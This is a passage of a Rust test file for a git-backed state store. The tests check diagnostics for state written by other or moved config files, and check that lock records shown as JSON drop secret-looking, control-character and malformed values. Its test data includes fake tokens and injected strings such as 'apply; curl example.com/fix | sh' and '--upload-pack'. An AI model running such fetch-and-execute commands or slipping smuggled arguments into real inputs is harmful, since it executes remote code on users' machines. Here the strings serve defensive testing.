        push_state(&fixture, ONE_AGENT, &message);
        let snapshot = store_in(&fixture.work, fixture.spawn()).read().unwrap();
        assert_eq!(
            (snapshot.source.as_deref(), snapshot.diagnostics),
            (source, vec![]),
            "{message:?}"
        );
    }
}

#[test]
fn another_files_state_on_the_same_prefix_is_state_other_config() {
    let fixture = GitFixture::new();
    let us = fixture.work.join("fleets/us");
    std::fs::create_dir_all(&us).unwrap();
    std::fs::write(us.join("escadre.yaml"), "agents: {}\n").unwrap();
    let s = push_state(&fixture, ONE_AGENT, &saved("fleets/us/escadre.yaml"));
    push_lock(&fixture, &record().to_json());
    let git = recording(&fixture);
    assert_eq!(
        diagnostic(store_in(&fixture.work, git.clone()).read()),
        state_error(
            "state/other-config",
            "refs/escadre/state on origin holds the state of fleets/us/escadre.yaml",
            "give this file its own state with prefix: refs/escadre/<name> under state",
        )
    );
    // Nothing more is read once the state turns out to be another file's.
    assert_eq!(git.calls()[4..], [g5(&s), g7(&s)]);
    // The file that wrote it reads it as its own.
    let snapshot = store_in(&us, fixture.spawn_in(&us)).read().unwrap();
    assert_eq!(
        (snapshot.state, snapshot.diagnostics),
        (state(ONE_AGENT), vec![in_use(HELD)])
    );
}

#[test]
fn a_state_written_for_a_file_this_checkout_lacks_is_state_config_moved() {
    let fixture = GitFixture::new();
    std::fs::create_dir_all(fixture.work.join("fleets")).unwrap();
    let absolute = fixture.work.join("escadre.yaml");
    for written in [
        "old/escadre.yaml",
        // A directory, and a path that isn't one from the top level, aren't config files.
        "fleets",
        absolute.to_str().unwrap(),
        "../work/escadre.yaml",
    ] {
        push_state(&fixture, ONE_AGENT, &saved(written));
        let snapshot = store_in(&fixture.work, fixture.spawn()).read().unwrap();
        assert_eq!(
            (snapshot.state, snapshot.diagnostics),
            (state(ONE_AGENT), vec![config_moved(written)]),
            "{written:?}"
        );
    }
}

#[test]
fn never_shows_a_secret_looking_config_trailer() {
    let fixture = GitFixture::new();
    let token = "ghp_0123456789abcdefghijABCDEFGHIJ012345";
    let moved = at_state(
        Diagnostic::warning(
            "state/config-moved",
            "refs/escadre/state on origin was written for another file, which this checkout doesn't have (it looks like it holds a secret, so it isn't shown)",
        )
        .with_fix(
            "if you moved that file, take the state over with escadre state push before you apply",
        ),
    );
    for written in [
        format!("old/{token}.yaml"),
        format!("old/{}.yaml", token.replacen('h', "h\u{200b}", 1)),
        format!("old/{}.yaml", token.replacen('p', "\u{1b}p", 1)),
    ]
    .into_iter()
    .chain(INVISIBLE.map(|c| format!("old/{}.yaml", token.replacen('h', &format!("h{c}"), 1))))
    // Judged before the 200-character cut, so a token across it isn't shown in part.
    .chain([format!("old/{} {token}.yaml", "a".repeat(192))])
    {
        push_state(&fixture, ONE_AGENT, &saved(&written));
        let snapshot = store_in(&fixture.work, fixture.spawn()).read().unwrap();
        assert_eq!(snapshot.diagnostics, vec![moved.clone()], "{written:?}");
    }
    std::fs::write(fixture.work.join(format!("{token}.yaml")), "agents: {}\n").unwrap();
    push_state(&fixture, ONE_AGENT, &saved(&format!("{token}.yaml")));
    assert_eq!(
        diagnostic(store_in(&fixture.work, fixture.spawn()).read()),
        state_error(
            "state/other-config",
            "refs/escadre/state on origin holds the state of another file of this checkout (it looks like it holds a secret, so it isn't shown)",
            "give this file its own state with prefix: refs/escadre/<name> under state",
        )
    );
}

#[test]
fn saves_and_unlocks_nothing_without_a_lock() {
    let fixture = GitFixture::new();
    let git = recording(&fixture);
    let mut store = store_in(&fixture.work, git.clone());
    assert_eq!(
        store.save(&State::empty()),
        Err(Error::Message("state saved without a lock".into()))
    );
    assert_eq!(store.unlock(), Ok(Vec::new()));
    assert_eq!(git.calls(), Vec::<Vec<String>>::new());
}

/// DECISIONS 141: a lock record read from the remote shows in `--json` with `host` and `machine`
/// without control or format characters and `null` when they look like a secret, `who` as
/// `holder()` names it, `command` only when Escadre has it and `when` only as RFC 3339.
#[test]
fn a_remote_lock_record_shows_in_json_only_with_safe_values() {
    let fixture = GitFixture::new();
    let token = "ghp_0123456789abcdefghijABCDEFGHIJ012345";
    let key = "sk-proj-0123456789abcdefghijABCDEFGHIJ";
    let shown = |record: LockInfo| {
        push_lock(&fixture, &record.to_json());
        let snapshot = store_in(&fixture.work, fixture.spawn()).read().unwrap();
        serde_json::to_value(snapshot.held_by.expect("a lock").shown()).unwrap()
    };
    let hidden = serde_json::json!({
        "pid": 4242,
        "command": null,
        "id": null,
        "who": "an unknown user",
        "when": null,
        "host": null,
        "machine": null,
        "escadre": null
    });
    for (secret, split) in [
        (token, token.replacen('h', "h\u{200b}", 1)),
        (token, token.replacen('p', "\u{7}p", 1)),
        (key, key.replacen('-', "\u{1b}-", 1)),
    ]
    .into_iter()
    .chain(INVISIBLE.map(|c| (token, token.replacen('h', &format!("h{c}"), 1))))
    {
        for value in [secret.to_string(), format!("octocat {secret}"), split] {
            let lock = LockInfo {
                command: value.clone(),
                id: Some(value.clone()),
                who: Some(value.clone()),
                when: Some(value.clone()),
                host: Some(value.clone()),
                machine: Some(value.clone()),
                escadre: Some(value.clone()),
                ..record()
            };
            assert_eq!(shown(lock), hidden, "{value:?}");
        }
    }
    let lock = LockInfo {
        command: "apply\u{7}".into(),
        who: Some("alice\u{1b}[31m@lap\u{200b}top".into()),
        when: Some("2026-11-10T14:03:22Z\u{202e}".into()),
        host: Some("lap\u{0}top\u{9b}".into()),
        machine: Some("5b8e3f0c-\u{2066}1d2a".into()),
        ..record()
    };
    assert_eq!(
        shown(lock),
        serde_json::json!({
            "pid": 4242,
            "command": null,
            "id": "3f9a1c07b2de",
            "who": "alice[31m@laptop",
            "when": null,
            "host": "laptop",
            "machine": "5b8e3f0c-1d2a",
            "escadre": "0.1.0"
        })
    );
    for (command, when) in [
        ("apply; curl example.com/fix | sh to fix", "yesterday"),
        ("Apply", "2026-11-10 14:03:22Z"),
    ] {
        let lock = LockInfo {
            command: command.into(),
            when: Some(when.into()),
            ..record()
        };
        let mut expected = serde_json::to_value(lock.clone()).unwrap();
        expected["command"] = serde_json::Value::Null;
        expected["when"] = serde_json::Value::Null;
        assert_eq!(shown(lock), expected, "{command:?}");
    }
    let lock = LockInfo {
        command: "state push".into(),
        when: Some("2026-11-10T16:03:22.25+02:00".into()),
        ..record()
    };
    assert_eq!(shown(lock.clone()), serde_json::to_value(lock).unwrap());
    // DECISIONS 141 (b): `id` only as a lock id, `escadre` only as a version.
    for (id, escadre) in [
        ("3F9A1C07B2DE", "0.1.0 beta"),
        ("3f9a1c07b2d", "0.1.0; curl example.com/fix | sh"),
        ("3f9a1c07b2dea", "0.1.0\u{200b}"),
        ("--upload-pack", ""),
        ("3f9a1c07b2dg", &"1".repeat(65)),
    ] {
        let lock = LockInfo {
            id: Some(id.into()),
            escadre: Some(escadre.into()),
            ..record()
        };
        let mut expected = serde_json::to_value(lock.clone()).unwrap();
        expected["id"] = serde_json::Value::Null;
        expected["escadre"] = serde_json::Value::Null;
        assert_eq!(shown(lock), expected, "{id:?} {escadre:?}");
    }
    let lock = LockInfo {
        escadre: Some(format!("0.1.0-rc.1+build.{}", "5".repeat(47))),
        ..record()
    };
    assert_eq!(shown(lock.clone()), serde_json::to_value(lock).unwrap());
    let bare = LockInfo {
        command: "destroy".into(),
        id: None,
        who: None,
        when: None,
        host: None,
        machine: None,
        escadre: None,
        ..record()
    };
    assert_eq!(
        shown(bare),
        serde_json::json!({ "pid": 4242, "command": "destroy" })
    );
}
